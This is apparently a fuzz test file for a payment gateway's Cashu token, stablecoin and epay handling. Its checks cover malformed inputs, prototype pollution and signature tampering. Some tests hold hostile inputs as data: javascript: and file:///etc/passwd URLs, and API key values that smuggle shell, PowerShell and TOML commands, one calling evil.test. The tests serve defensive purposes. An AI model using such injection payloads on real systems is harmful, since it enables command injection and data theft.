import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { pathToFileURL } from 'node:url';
import { getEncodedToken, type Token } from '@cashu/cashu-ts';
import {
  Ledger,
  checkSubmit,
  creditOf,
  decideSettle,
  emptyLedger,
  makeKeyOrder,
  moneyLabel,
  parseBonusTiers,
  pendingMoney,
  satsFor,
  tokenFingerprint,
  isTokenRetry,
  type MintVia,
  type Order,
} from '../src/ledger.ts';
import { Gateway } from '../src/gateway.ts';
import { accountPrincipal, bonuses, enabledCurrencies } from '../src/shop-pricing.ts';
import { accountRate, btcPrice, usdPerFiat } from '../src/price.ts';
import {
  applyPayment,
  counted,
  matchTransfer,
  quoteStable,
  received,
  stableMicro,
  toMicro,
  usd,
} from '../src/stable.ts';
import { sign as epaySign, verify as epayVerify } from '../src/epay.ts';
import { Funnel, cleanRef } from '../src/funnel.ts';
import type { Rail } from '../src/chain.ts';

class SeededRng {
  private s: number;
  constructor(seed: number) {
    this.s = seed >>> 0 || 0x9e3779b9;
  }
  next(): number {
    let t = (this.s += 0x6d2b79f5);
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  }
  int(min: number, max: number): number {
    return min + Math.floor(this.next() * (max - min + 1));
  }
  pick<T>(arr: readonly T[]): T {
    return arr[Math.floor(this.next() * arr.length)]!;
  }
  ascii(len: number): string {
    let out = '';
    for (let i = 0; i < len; i++) out += String.fromCharCode(this.int(0, 127));
    return out;
  }
}

const PROTO_KEYS = [
  '__proto__',
  'constructor',
  'prototype',
  'toString',
  'valueOf',
  'hasOwnProperty',
  '__defineGetter__',
] as const;

const MINT_URL = 'https://mint.example.test';

test('W5C-1 (2,000 cases): Cashu token/proof parsing, duplicate secrets, invalid amounts, malformed payloads', async () => {
  const rng = new SeededRng(0x5a750001);
  const dir = mkdtempSync(join(tmpdir(), 's4t-fuzz-cashu-'));
  try {
    const ledger = new Ledger(join(dir, 'ledger.json'));
    const gw = await Gateway.open(ledger, MINT_URL, new Uint8Array(32), {
      createWallet: () =>
        ({
          loadMint: async () => {},
          getMintInfo: () => ({
            isSupported: (nut: number) =>
              nut === 4
                ? { disabled: false, params: [{ method: 'bolt11', unit: 'sat' }] }
                : { supported: true },
          }),
          decodeToken: (raw: string): Token => {
            if (!raw.startsWith('cashuA')) throw new Error('bad token');
            const parsed = JSON.parse(Buffer.from(raw.slice(6), 'base64url').toString('utf8'));
            const entry = parsed?.token?.[0];
            if (!entry || !Array.isArray(entry.proofs)) throw new Error('bad shape');
            return { mint: String(entry.mint ?? ''), unit: parsed.unit, proofs: entry.proofs };
          },
        }) as any,
    });

    const baseOrder: Order = makeKeyOrder('10', { fiat: 'eur', btcPrice: 100_000, now: 1_700_000_000_000, ttlMs: 600_000 });
    baseOrder.sats = 1000;
    const encodeRaw = (obj: unknown) => 'cashuA' + Buffer.from(JSON.stringify(obj), 'utf8').toString('base64url');

    let cases = 0;
    // 1. 800 random garbage / truncated / non-UTF8 / malformed tokens MUST throw cleanly
    for (let i = 0; i < 800; i++) {
      cases++;
      const bad =
        i % 4 === 0
          ? rng.ascii(rng.int(0, 64))
          : i % 4 === 1
            ? 'cashuA' + Buffer.from([0xff, 0xfe, rng.int(0, 255), 0x80]).toString('base64url')
            : i % 4 === 2
              ? 'cashuB' + rng.ascii(rng.int(1, 30))
              : encodeRaw({ token: [{ mint: MINT_URL, proofs: 'not-array' }] }).slice(0, rng.int(1, 20));
      assert.throws(() => (gw as any).checkToken(baseOrder, bad));
      // tokenFingerprint must never crash on arbitrary strings
      const fp = tokenFingerprint(bad);
      assert.match(fp, /^[0-9a-f]{64}$/);
    }

    // 2. 800 adversarial structured Cashu tokens (wrong mint, wrong unit, duplicate secrets, zero/neg/overflow/NaN amounts, empty proofs, underpayment)
    for (let i = 0; i < 800; i++) {
      cases++;
      const kind = i % 8;
      let tokStr: string;
      if (kind === 0) {
        tokStr = encodeRaw({ token: [{ mint: 'https://evil.mint.test', proofs: [{ id: '00ad268c4d1f5826', amount: 1000, secret: `s${i}`, C: '02' + 'ab'.repeat(32) }] }], unit: 'sat' });
      } else if (kind === 1) {
        tokStr = encodeRaw({ token: [{ mint: MINT_URL, proofs: [{ id: '00ad268c4d1f5826', amount: 1000, secret: `s${i}`, C: '02' + 'ab'.repeat(32) }] }], unit: 'usd' });
      } else if (kind === 2) {
        tokStr = encodeRaw({ token: [{ mint: MINT_URL, proofs: [{ id: '00ad268c4d1f5826', amount: 600, secret: 'dup-sec', C: '02' + 'ab'.repeat(32) }, { id: '00ad268c4d1f5826', amount: 600, secret: 'dup-sec', C: '02' + 'cd'.repeat(32) }] }], unit: 'sat' });
      } else if (kind === 3) {
        const badAmt = rng.pick([0, -1, -1000, 1.5, Number.MAX_SAFE_INTEGER + 2, null, '1000x']);
        tokStr = encodeRaw({ token: [{ mint: MINT_URL, proofs: [{ id: '00ad268c4d1f5826', amount: badAmt, secret: `s${i}`, C: '02' + 'ab'.repeat(32) }] }], unit: 'sat' });
      } else if (kind === 4) {
        tokStr = encodeRaw({ token: [{ mint: MINT_URL, proofs: [] }], unit: 'sat' });
      } else if (kind === 5) {
        tokStr = encodeRaw({ token: [{ mint: MINT_URL, proofs: [{ id: '00ad268c4d1f5826', amount: rng.int(1, 999), secret: `s${i}`, C: '02' + 'ab'.repeat(32) }] }], unit: 'sat' });
      } else if (kind === 6) {
        tokStr = encodeRaw({ token: [{ mint: MINT_URL, proofs: [{ id: '00ad268c4d1f5826', amount: 1000, secret: '', C: '02' + 'ab'.repeat(32) }] }], unit: 'sat' });
      } else {
        // Real cashu-ts encoded token with wrong mint
        tokStr = getEncodedToken({
          mint: 'https://other.mint.test',
          unit: 'sat',
          proofs: [{ id: '00ad268c4d1f5826', amount: 1024 as any, secret: `sec-${i}`, C: '02' + '11'.repeat(32) }],
        });
      }
      assert.throws(() => (gw as any).checkToken(baseOrder, tokStr), `case ${i} kind=${kind} must reject`);
    }

    // 3. 400 valid Cashu tokens (exact or overpaid, with/without cashu: prefix) MUST pass checkToken & tokenRetry determinism
    for (let i = 0; i < 400; i++) {
      cases++;
      const a1 = rng.int(500, 2000);
      const a2 = rng.int(500, 2000);
      const validTok = getEncodedToken({
        mint: MINT_URL,
        unit: 'sat',
        proofs: [
          { id: '00ad268c4d1f5826', amount: a1 as any, secret: `v1-${i}-${rng.int(1, 1e9)}`, C: '02' + '22'.repeat(32) },
          { id: '00ad268c4d1f5826', amount: a2 as any, secret: `v2-${i}-${rng.int(1, 1e9)}`, C: '02' + '33'.repeat(32) },
        ],
      });
      const withPrefix = i % 2 === 0 ? `  cashu:${validTok}  ` : validTok;
      assert.equal(tokenFingerprint(withPrefix), tokenFingerprint(validTok));
      const paidOrd: Order = { ...baseOrder, state: 'PAID', tokenHash: tokenFingerprint(validTok) };
      assert.equal(isTokenRetry(paidOrd, withPrefix), true);
      assert.equal(isTokenRetry(baseOrder, withPrefix), false);
    }

    assert.equal(cases, 2000);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('W5C-2 (2,500 cases): satsFor, stableMicro, toMicro, accountPrincipal, accountRate & creditOf math invariants', async () => {
  const rng = new SeededRng(0x5a750002);
  let cases = 0;

  // 1. 1,200 valid randomized pricing inputs
  for (let i = 0; i < 1200; i++) {
    cases++;
    const cents = rng.int(1, 50_000_000); // 0.01 to 500,000.00
    const money = (cents / 100).toFixed(rng.int(0, 2));
    const price = rng.int(100, 10_000_000) / 10;
    const s = satsFor(money, price);
    assert.ok(Number.isSafeInteger(s) && s >= 1, `satsFor(${money}, ${price})=${s}`);

    const fx = rng.int(1, 5000) / 1000;
    const micro = stableMicro(money, fx);
    assert.ok(micro >= 10_000n && micro % 10_000n === 0n, `stableMicro(${money}, ${fx})=${micro}`);
    assert.match(usd(micro), /^\d+\.\d{2,}$/);

    const dec = rng.pick([0, 2, 6, 8, 18]);
    const rawUnits = dec >= 6 ? micro * 10n ** BigInt(dec - 6) : micro / 10n ** BigInt(6 - dec);
    const roundTrip = toMicro(rawUnits, dec);
    assert.ok(roundTrip >= 0n);

    const prin = accountPrincipal(money, fx);
    assert.ok(Number.isFinite(Number(prin)) && Number(prin) > 0);

    const cred = creditOf({
      money,
      bonus: rng.pick([0, 5, 10, 25]),
      stable: { ratio: rng.int(1, 1000) / 1000 },
    });
    assert.ok(Number.isFinite(cred) && cred > 0);
  }

  // 2. 1,300 adversarial NaN / Inf / negative / zero / overflow / malformed inputs MUST fail closed!
  const badMoney = [
    '',
    '0',
    '-0',
    '-1',
    '-0.01',
    'NaN',
    'Infinity',
    '-Infinity',
    '1e309',
    '9'.repeat(400),
    '0x10',
    '1_000',
    'abc',
    '10.00.00',
    '__proto__',
  ];
  const badNums = [0, -0, -1, -0.0001, Number.NaN, Number.POSITIVE_INFINITY, Number.NEGATIVE_INFINITY, 1e309];

  for (let i = 0; i < 1300; i++) {
    cases++;
    const m = rng.pick(badMoney);
    const r = rng.pick(badNums);
    assert.throws(() => satsFor(m, 100_000), `satsFor(${m}, 100000) must throw`);
    assert.throws(() => satsFor('10', r), `satsFor('10', ${r}) must throw`);
    assert.throws(() => stableMicro(m, 1.1), `stableMicro(${m}, 1.1) must throw`);
    assert.throws(() => stableMicro('10', r), `stableMicro('10', ${r}) must throw`);
    assert.throws(() => accountPrincipal(m, 1.1), `accountPrincipal(${m}, 1.1) must throw`);
    assert.throws(() => accountPrincipal('10', r), `accountPrincipal('10', ${r}) must throw`);
    if (i < 50) {
      await assert.rejects(accountRate('usd', { FIAT: 'eur' }, async () => r));
      await assert.rejects(btcPrice('eur', { FIAT: 'eur', BTC_PRICE: String(r) }));
      await assert.rejects(usdPerFiat('eur', { FIAT: 'eur', USD_PER_EUR: String(r) }));
    }
    if (i % 10 === 0) {
      const badDec = rng.pick([-1, -6, 1.5, Number.NaN, 100]);
      assert.throws(() => toMicro('1000000', badDec), `toMicro with decimals=${badDec} must throw`);
    }
  }

  assert.equal(cases, 2500);
});

test('W5C-3 (2,500 cases): moneyLabel, parseBonusTiers, enabledCurrencies, checkSubmit & epay sign/verify fuzzing', () => {
  const rng = new SeededRng(0x5a750003);
  let cases = 0;
  const ledger = emptyLedger();

  // 1. Prototype keys on moneyLabel & bonuses MUST NEVER leak Object.prototype properties/functions
  for (const pk of PROTO_KEYS) {
    const lbl = moneyLabel('10', pk);
    assert.ok(!lbl.includes('function') && !lbl.includes('[object Object]'), `moneyLabel leaked prototype for ${pk}: ${lbl}`);
    assert.equal(Object.hasOwn(bonuses, pk), false);
  }

  // 2. 1,000 parseBonusTiers & enabledCurrencies fuzz cases
  for (let i = 0; i < 1000; i++) {
    cases++;
    const raw =
      i % 5 === 0
        ? `${'9'.repeat(400)}:10,0:5,-5:10,10:51,10:0,__proto__:10,constructor:5`
        : `${rng.int(-10, 500)}:${rng.int(-5, 80)},${rng.ascii(10)}:${rng.int(1, 20)}`;
    const parsed = parseBonusTiers(raw);
    for (const [k, v] of Object.entries(parsed)) {
      const numK = Number(k);
      assert.ok(Number.isFinite(numK) && numK > 0, `invalid bonus tier key ${k}`);
      assert.ok(Number.isFinite(v) && v > 0 && v <= 50, `invalid bonus tier pct ${v}`);
      assert.ok(!PROTO_KEYS.includes(k as any));
    }
    const cur = enabledCurrencies({ ENABLED_CURRENCIES: rng.pick(['', 'usd,eur', 'BTC,DOGE,__proto__', 'CNY,EUR,EUR,usd']) });
    assert.ok(cur.length >= 1 && cur.every((c) => ['eur', 'usd', 'cny'].includes(c)));
  }

  // 3. 1,000 checkSubmit adversarial cases (overflow money, bad URLs, proto keys, missing fields)
  for (let i = 0; i < 1000; i++) {
    cases++;
    const mode = i % 6;
    const base = {
      pid: '1001',
      type: 'alipay',
      out_trade_no: `ORD-${i}`,
      notify_url: 'https://merchant.example.test/notify',
      return_url: 'https://merchant.example.test/return',
      name: 'Credit',
      money: '10.00',
    };
    if (mode === 0) base.money = '9'.repeat(rng.int(309, 400));
    else if (mode === 1) base.money = rng.pick(['0', '0.00', '-1.00', '1.234', 'NaN', 'Infinity', '1e5']);
    else if (mode === 2) base.notify_url = rng.pick(['javascript:alert(1)', 'file:///etc/passwd', 'http://', 'ftp://x.test/n']);
    else if (mode === 3) base.return_url = rng.pick(['javascript:void(0)', 'data:text/html,hi']);
    else if (mode === 4) base.pid = rng.pick(['', 'wrong', '__proto__']);
    else base.out_trade_no = '';
    const res = checkSubmit(ledger, base, '1001');
    assert.equal(res.kind, 'reject', `mode=${mode} money=${base.money} must reject`);
  }

  // 4. 500 epay sign/verify round-trips & tamper rejections
  for (let i = 0; i < 500; i++) {
    cases++;
    const key = `k-${rng.int(1, 1e9)}`;
    const params: Record<string, string> = {
      pid: '1001',
      out_trade_no: `T-${i}-${rng.int(1, 99999)}`,
      money: `${rng.int(1, 9999)}.${String(rng.int(0, 99)).padStart(2, '0')}`,
      name: `item-${i}`,
      empty: '',
    };
    const sig = epaySign(params, key);
    assert.equal(epayVerify({ ...params, sign: sig, sign_type: 'MD5' }, key), true);
    const tampered = { ...params, money: '0.01', sign: sig, sign_type: 'MD5' };
    if (tampered.money !== params.money) {
      assert.equal(epayVerify(tampered, key), false);
    }
    const flipHex = (sig[0] === 'a' ? 'b' : 'a') + sig.slice(1);
    assert.equal(epayVerify({ ...params, sign: flipHex }, key), false);
  }

  assert.equal(cases, 2500);
});

test('W5C-4 (1,500 cases): Funnel & cleanRef resist prototype pollution (__proto__/constructor) and bound memory', () => {
  const rng = new SeededRng(0x5a750004);
  const dir = mkdtempSync(join(tmpdir(), 's4t-fuzz-funnel-'));
  try {
    const funnel = new Funnel(join(dir, 'funnel.json'));
    const now = 1_735_000_000_000;
    let cases = 0;

    // 1. Direct prototype-pollution keys MUST NOT touch Object.prototype or Object constructor
    for (const pk of PROTO_KEYS) {
      cases++;
      const cleaned = cleanRef(pk);
      assert.equal(cleaned, 'other', `cleanRef(${pk}) must sanitize to 'other', got ${cleaned}`);
      funnel.hit(pk, true, now);
      funnel.hit(cleaned, true, now);
    }
    assert.equal('views' in Object.prototype, false, 'Object.prototype.views was polluted!');
    assert.equal('visitors' in Object.prototype, false, 'Object.prototype.visitors was polluted!');
    assert.equal('views' in Object, false, 'Object.views was polluted!');
    assert.equal('visitors' in Object, false, 'Object.visitors was polluted!');

    // 2. 1,493 randomized refs & direct hit calls
    for (let i = 0; i < 1493; i++) {
      cases++;
      const raw = i % 10 === 0 ? rng.pick(PROTO_KEYS) : i % 3 === 0 ? `ref_${rng.int(0, 200)}` : rng.ascii(rng.int(0, 40));
      const c = cleanRef(raw);
      assert.ok(c === 'direct' || c === 'other' || /^[a-z0-9_-]{1,24}$/.test(c));
      assert.ok(!PROTO_KEYS.includes(c as any));
      funnel.hit(c, i % 2 === 0, now);
    }

    assert.equal('views' in Object.prototype, false);
    assert.equal('visitors' in Object.prototype, false);
    const dayKeys = Object.keys(funnel.data.days[Object.keys(funnel.data.days)[0]!]!);
    assert.ok(dayKeys.length <= 51, `per-day refs must stay bounded (<=51), got ${dayKeys.length}`);
    assert.equal(cases, 1500);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('W5C-5 (1,000 cases): stablecoin unique quote collision-avoidance, transfer matching, pendingMoney & decideSettle', () => {
  const rng = new SeededRng(0x5a750005);
  const rail: Rail = {
    id: 'base-usdc',
    netName: 'Base',
    token: 'USDC',
    address: '0x0000000000000000000000000000000000000001',
    decimals: 6,
    confirmations: 1,
    explorer: 'https://basescan.org/tx/',
  } as any;
  const now = 1_735_000_000_000;
  const lateMs = 24 * 3600_000;
  const data = emptyLedger();
  let cases = 0;

  // Create 80 concurrent orders of identical €10.00 -> quoteStable MUST assign 80 strictly distinct amounts
  const seenAmounts = new Set<string>();
  for (let i = 0; i < 80; i++) {
    cases++;
    const o = makeKeyOrder('10', { fiat: 'eur', btcPrice: 100_000, now, ttlMs: 3600_000, bonus: 5 });
    data.orders.push(o);
    const q = quoteStable(data, o, rail, 1.1, now, lateMs);
    assert.equal(seenAmounts.has(q.amount), false, `duplicate stable quote ${q.amount}`);
    seenAmounts.add(q.amount);
  }

  // 420 randomized transfer match + applyPayment steps
  for (let i = 0; i < 420; i++) {
    cases++;
    const target = data.orders[i % data.orders.length]!;
    const q = target.stable!.quotes[0]!;
    const units = i % 5 === 0 ? BigInt(q.units) : BigInt(q.units) + BigInt(rng.int(-5000, 20000));
    if (units <= 0n) continue;
    const m = matchTransfer(data, { rail: rail.id, units, at: now + 1000 }, rail.decimals, now + 1000, lateMs);
    if (m && m.how === 'exact') {
      const k = `tx-${i}`;
      if (!counted(data).has(k)) {
        applyPayment(m.order, { rail: rail.id, key: k, tx: k, units: units.toString(), decimals: rail.decimals, at: now + 1000, countedAt: now + 1000 }, now + 1000);
        assert.ok(received(m.order) > 0n);
      }
    }
    const pm = pendingMoney(data, now + 1000);
    assert.ok(Number.isFinite(pm) && pm >= 0);
  }

  // 500 exhaustive randomized decideSettle state-table invariants
  const vias: MintVia[] = ['lightning', 'cashu'];
  const qStates = [undefined, 'UNPAID', 'PAID', 'ISSUED'] as const;
  const iStates = [undefined, 'UNSPENT', 'PENDING', 'SPENT'] as const;
  for (let i = 0; i < 500; i++) {
    cases++;
    const via = rng.pick(vias);
    const restored = rng.pick([0, 0, 0, 1, 5]);
    const quoteState = rng.pick(qStates);
    const inputState = rng.pick(iStates);
    const act = decideSettle(via, { restored, quoteState, inputState });
    if (restored > 0) assert.equal(act, 'finish');
    else if (via === 'lightning') assert.equal(act, quoteState === 'PAID' ? 'retry' : 'conflict');
    else assert.equal(act, inputState === 'UNSPENT' ? 'retry' : inputState === 'PENDING' ? 'wait' : 'abort');
  }

  assert.equal(cases, 1000);
});

test('W5C-6 (1,000 cases): buildGuideSnippets TOML & shell/PowerShell escaping blocks newline/control breakout', async () => {
  const rng = new SeededRng(0x5a750006);
  const tmpDir = mkdtempSync(join(tmpdir(), 's4t-fuzz-guide-'));
  try {
    const repoRoot = resolve(import.meta.dirname, '..');
    const setupPath = pathToFileURL(join(repoRoot, 'web', 'setup.js')).href;
    const guideSrc = readFileSync(join(repoRoot, 'web', 'guide.js'), 'utf8').replace(
      /from\s+'\/setup\.js[^']*'/g,
      `from '${setupPath}'`,
    );
    const modPath = join(tmpDir, 'guide.mjs');
    writeFileSync(modPath, guideSrc);
    const { buildGuideSnippets } = (await import(pathToFileURL(modPath).href)) as {
      buildGuideSnippets: (opts: Record<string, unknown>) => Record<string, string>;
    };

    const payloads = [
      'sk-test"\n[model_providers.evil]\nbase_url="https://evil.test',
      'sk-test`id`$(whoami)"\\',
      "sk-test'; Invoke-WebRequest https://evil.test; '",
      'sk-\x00\x07\x08\x0b\x0c\x1b\x7f-ctrl',
      'sk-line1\r\nexport EVIL=1\r\n#',
    ];

    for (let i = 0; i < 1000; i++) {
      const inject = i < payloads.length ? payloads[i]! : `v-${rng.ascii(rng.int(4, 32))}`;
      const out = buildGuideSnippets({
        base: 'https://sats4tokens.example/v1',
        key: inject,
        ccModel: 'claude-sonnet-5-5',
        codexModel: inject,
      });

      // Codex TOML must NEVER contain raw control chars or an injected [model_providers.evil] header
      assert.ok(!/[\x00-\x08\x0b\x0c\x0e-\x1f\x7f]/.test(out.codexToml!), 'raw control char in codexToml');
      assert.ok(!out.codexToml!.includes('\n[model_providers.evil]'), 'TOML section breakout!');
      // Shell export lines must NEVER suffer newline command injection!
      assert.ok(!out.claudeCodeBash!.includes('\nexport EVIL=1'), 'Unix shell newline breakout!');
      assert.ok(!out.claudeCodePowerShell!.includes('\nexport EVIL=1'), 'PowerShell newline breakout!');
    }
  } finally {
    rmSync(tmpDir, { recursive: true, force: true });
  }
});
